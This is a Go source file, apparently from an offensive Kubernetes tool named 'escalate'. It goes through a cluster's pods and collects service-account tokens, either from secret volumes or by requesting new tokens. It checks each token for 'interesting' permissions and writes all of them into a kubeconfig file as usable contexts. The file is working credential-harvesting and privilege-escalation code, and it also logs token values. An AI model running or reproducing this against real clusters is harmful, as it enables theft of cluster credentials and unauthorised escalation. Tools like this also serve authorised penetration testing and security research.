package escalate

import (
	"context"
	"log/slog"
	"os"
	"sync"

	v1 "k8s.io/api/core/v1"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/client-go/kubernetes"
	_ "k8s.io/client-go/plugin/pkg/client/auth"
	"k8s.io/client-go/rest"
	"k8s.io/client-go/tools/clientcmd"
	clientcmdapi "k8s.io/client-go/tools/clientcmd/api"
)

type Escalate struct {
	mu             sync.Mutex
	c              *Config
	logger         *slog.Logger
	kc             *rest.Config
	kubeConfigData clientcmdapi.Config
}

func NewEscalate(c *Config, logger *slog.Logger, kc *rest.Config, kubeConfigData clientcmdapi.Config) *Escalate {
	return &Escalate{
		c:              c,
		logger:         logger,
		kc:             kc,
		kubeConfigData: kubeConfigData,
	}
}

func (k *Escalate) ProcessPods(ctx context.Context, pods <-chan v1.Pod, tokens chan<- *Token) {
	// Create clientset
	clientset, err := kubernetes.NewForConfig(k.kc)
	if err != nil {
		k.logger.Error("could not create Kubernetes client in ProcessPods", "error", err)
		return
	}

	// Get our hostname, which inside a Kubernetes cluster is also our pod name
	hostname, err := os.Hostname()
	if err != nil {
		k.logger.Error("could not get hostname in ProcessPods", "error", err)
	}

	k.logger.Info("starting pod processor", "hostname", hostname)

	for {
		// Listen to the pods channel
		pod := <-pods

		if k.c.IgnoreOwnPod && pod.GetName() == hostname {
			k.logger.Debug("skipping own pod", "hostname", hostname, "namespace", pod.GetNamespace(), "name", pod.GetName())
			continue
		}

		k.logger.Debug("processing pod", "namespace", pod.GetNamespace(), "name", pod.GetName())

		// Skip if node set and this is not our node
		if k.c.Node != "" {
			k.logger.Debug("processing token on node", "node", k.c.Node)
			if pod.Spec.NodeName != k.c.Node {
				k.logger.Debug("ignoring node", "node", k.c.Node, "podSpecNodeName", pod.Spec.NodeName)
				continue
			}
		}

		// Skip if namespace is not the one we are targeting
		if k.c.Namespace != "" {
			if pod.GetNamespace() != k.c.Namespace {
				k.logger.Debug("skipping pod as namespace does not match request", "namespace", pod.GetNamespace(), "name", pod.GetName(), "requestedNamespace", k.c.Namespace)
				continue
			}
		}

		if !k.c.TokenRequestsSupported {
			k.logger.Debug("processing secret volumes")
			secretVolumesToProcess := make(map[string]string)

			// Find the secret volumes
			for _, volume := range pod.Spec.Volumes {
				if volume.Secret != nil {
					k.logger.Debug("found secret volume", "namespace", pod.GetNamespace(), "name", volume.Secret.SecretName)
					secretVolumesToProcess[volume.Secret.SecretName] = pod.GetNamespace()
				}
			}

			for name, namespace := range secretVolumesToProcess {
				secret, err := clientset.CoreV1().Secrets(namespace).Get(ctx, name, metav1.GetOptions{})
				if err != nil {
					// Just log the error but carry on as we may just not have access to the secret
					k.logger.Error("could not retrieve secret, continuining", "error", err)
					continue
				}

				if secret.Type == "kubernetes.io/service-account-token" {
					k.logger.Debug("processing secret", "namespace", namespace, "name", name, "type", secret.Type)
					if k.c.ServiceAccount != "" {
						if namespace != k.c.Namespace || secret.Annotations["kubernetes.io/service-account.name"] != k.c.ServiceAccount {
							// Skip if a specific serviceAccount is requested and this isn't it
							// This would be more efficient if we knew the secret name up front but
							// sometimes we don't.
							continue
						}
					}

					tokenPayload, err := getPayloadFromToken(string(secret.Data["token"]))
					if err != nil {
						k.logger.Error("could not get token payload from secret", "error", err)
					}

					token, err := k.NewToken(tokenPayload)
					if err != nil {
						k.logger.Error("could not create token", "error", err)
						continue
					}
					tokens <- token
				}
			}
		} else {
			token, err := k.GetToken(ctx, pod)
			if err != nil {
				k.logger.Debug("error generating token", "error", err, "namespace", pod.GetNamespace(), "name", pod.GetName())
				continue
			}
			k.logger.Debug("token generated", "namespace", pod.GetNamespace(), "name", pod.GetName(), "token", token)

			tokens <- token
		}
	}
}

func (k *Escalate) ProcessTokens(ctx context.Context, clusterName string, tokens <-chan *Token, count *int) error {
	k.logger.Info("starting token processor")
	for {
		token := <-tokens

		k.logger.Debug("processing token", "namespace", token.Namespace, "serviceAccount", token.ServiceAccountName)
		name := generateName(token)

		if k.c.CheckPermissions {
			for _, permission := range DefaultInterestingPermissions {
				k.logger.Debug("checking permissions", "namespace", token.Namespace, "resource", permission.Resource, "verb", permission.Verb, "value", token.Value)
				accessCheck, reason, err := k.AccessCheck(ctx, token, permission)
				if err != nil {
					k.logger.Error("access check failed", "error", err)
					continue
				}
				if accessCheck {
					k.logger.Info("interesting permission found", "context", name, "namespace", token.Namespace, "resource", permission.Resource, "verb", permission.Verb)
					k.logger.Debug("reason", "reason", reason)
				}
			}
		}

		err := k.GenerateKubeConfigEntry(name, clusterName, token)
		if err != nil {
			return err
		}

		(*count)++
	}
}

func generateName(token *Token) string {
	return token.Namespace + "-" + token.ServiceAccountName
}

func (k *Escalate) GenerateKubeConfigEntry(name string, clusterName string, token *Token) error {
	k.logger.Debug("generate kubeconfig entry", "namespace", token.Namespace, "serviceAccount", token.ServiceAccountName)
	// Ensure only one goroutine can update the kubeconfig data at a time
	k.mu.Lock()
	defer k.mu.Unlock()

	// Add auth and context entries to kubeconfig for the identified serviceAccount
	k.kubeConfigData.AuthInfos[name] = &clientcmdapi.AuthInfo{
		Token: token.Value,
	}
	k.kubeConfigData.Contexts[name] = &clientcmdapi.Context{
		Cluster:   clusterName,
		AuthInfo:  name,
		Namespace: token.Namespace,
	}

	// Set the current context to the first context entry
	for context := range k.kubeConfigData.Contexts {
		k.kubeConfigData.CurrentContext = context
		break
	}

	// Marshal kubeConfigData to disk
	err := clientcmd.WriteToFile(k.kubeConfigData, k.c.KubeConfigOutputFile)
	if err != nil {
		return err
	}

	return nil
}
